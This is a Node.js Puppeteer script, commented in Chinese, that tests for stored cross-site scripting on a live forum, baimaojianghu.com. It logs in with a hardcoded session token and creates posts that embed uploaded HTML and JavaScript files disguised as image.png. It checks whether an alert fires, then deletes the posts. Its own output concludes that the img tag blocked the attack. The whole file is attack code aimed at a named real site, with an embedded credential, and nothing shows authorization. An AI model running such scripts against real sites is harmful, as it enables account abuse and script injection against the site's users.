const puppeteer = require('puppeteer-core');

(async () => {
  console.log('=== XSS高级绕过验证 ===\n');
  
  const executablePath = '/snap/bin/chromium';
  
  try {
    const browser = await puppeteer.launch({
      executablePath,
      headless: true,
      args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage', '--disable-gpu']
    });
    
    const page = await browser.newPage();
    
    let xssTriggered = false;
    let alertMessage = '';
    
    page.on('dialog', async dialog => {
      xssTriggered = true;
      alertMessage = dialog.message();
      console.log(`\n🚨🚨🚨 XSS触发！Alert: ${alertMessage}\n`);
      await dialog.accept();
    });
    
    const TOKEN = 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY';
    
    // 测试上传的HTML文件
    const htmlUrl = 'https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b13cb56629a5.77186749/image.png';
    const jsUrl = 'https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b13cb6329f69.18611495/image.png';
    
    console.log('[测试1] 创建包含HTML文件的帖子...');
    await page.goto('https://www.baimaojianghu.com');
    await page.evaluate((token) => {
      localStorage.setItem('token', token);
    }, TOKEN);
    
    const response1 = await page.evaluate(async (url) => {
      const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/create', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'token': localStorage.getItem('token')
        },
        body: JSON.stringify({
          title: '【XSS测试HTML】请勿回复',
          content: `![test](${url})`,
          type: 'tech',
          list_section: 'tech'
        })
      });
      return await res.json();
    }, htmlUrl);
    
    if (response1.code === 0) {
      const postId1 = response1.data.id;
      console.log(`✓ 帖子创建成功: ID=${postId1}\n`);
      
      console.log('[测试1] 访问帖子...');
      await page.goto(`https://www.baimaojianghu.com/post/${postId1}`, { 
        waitUntil: 'networkidle2',
        timeout: 30000
      });
      
      await new Promise(resolve => setTimeout(resolve, 3000));
      
      if (xssTriggered) {
        console.log('🚨 HTML文件触发了XSS！');
      } else {
        console.log('✗ HTML文件未触发XSS');
      }
      
      // 删除帖子
      await page.evaluate(async (postId) => {
        await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/delete', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'token': localStorage.getItem('token')
          },
          body: JSON.stringify({ id: postId })
        });
      }, postId1);
    }
    
    // 重置XSS标志
    xssTriggered = false;
    
    console.log('\n[测试2] 创建包含JS文件的帖子...');
    const response2 = await page.evaluate(async (url) => {
      const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/create', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'token': localStorage.getItem('token')
        },
        body: JSON.stringify({
          title: '【XSS测试JS】请勿回复',
          content: `![test](${url})`,
          type: 'tech',
          list_section: 'tech'
        })
      });
      return await res.json();
    }, jsUrl);
    
    if (response2.code === 0) {
      const postId2 = response2.data.id;
      console.log(`✓ 帖子创建成功: ID=${postId2}\n`);
      
      console.log('[测试2] 访问帖子...');
      await page.goto(`https://www.baimaojianghu.com/post/${postId2}`, { 
        waitUntil: 'networkidle2',
        timeout: 30000
      });
      
      await new Promise(resolve => setTimeout(resolve, 3000));
      
      if (xssTriggered) {
        console.log('🚨 JS文件触发了XSS！');
      } else {
        console.log('✗ JS文件未触发XSS');
      }
      
      // 删除帖子
      await page.evaluate(async (postId) => {
        await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/delete', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'token': localStorage.getItem('token')
          },
          body: JSON.stringify({ id: postId })
        });
      }, postId2);
    }
    
    await browser.close();
    
    console.log('\n=== 测试结果 ===\n');
    if (xssTriggered) {
      console.log('🚨🚨🚨 XSS成功触发！');
      console.log('攻击链完全可行！');
    } else {
      console.log('✗ 所有XSS尝试均未成功');
      console.log('\n结论: 前端使用<img>标签，浏览器安全机制阻止了XSS');
    }
    
  } catch (error) {
    console.error('\n✗ 测试失败:', error.message);
    process.exit(1);
  }
})();
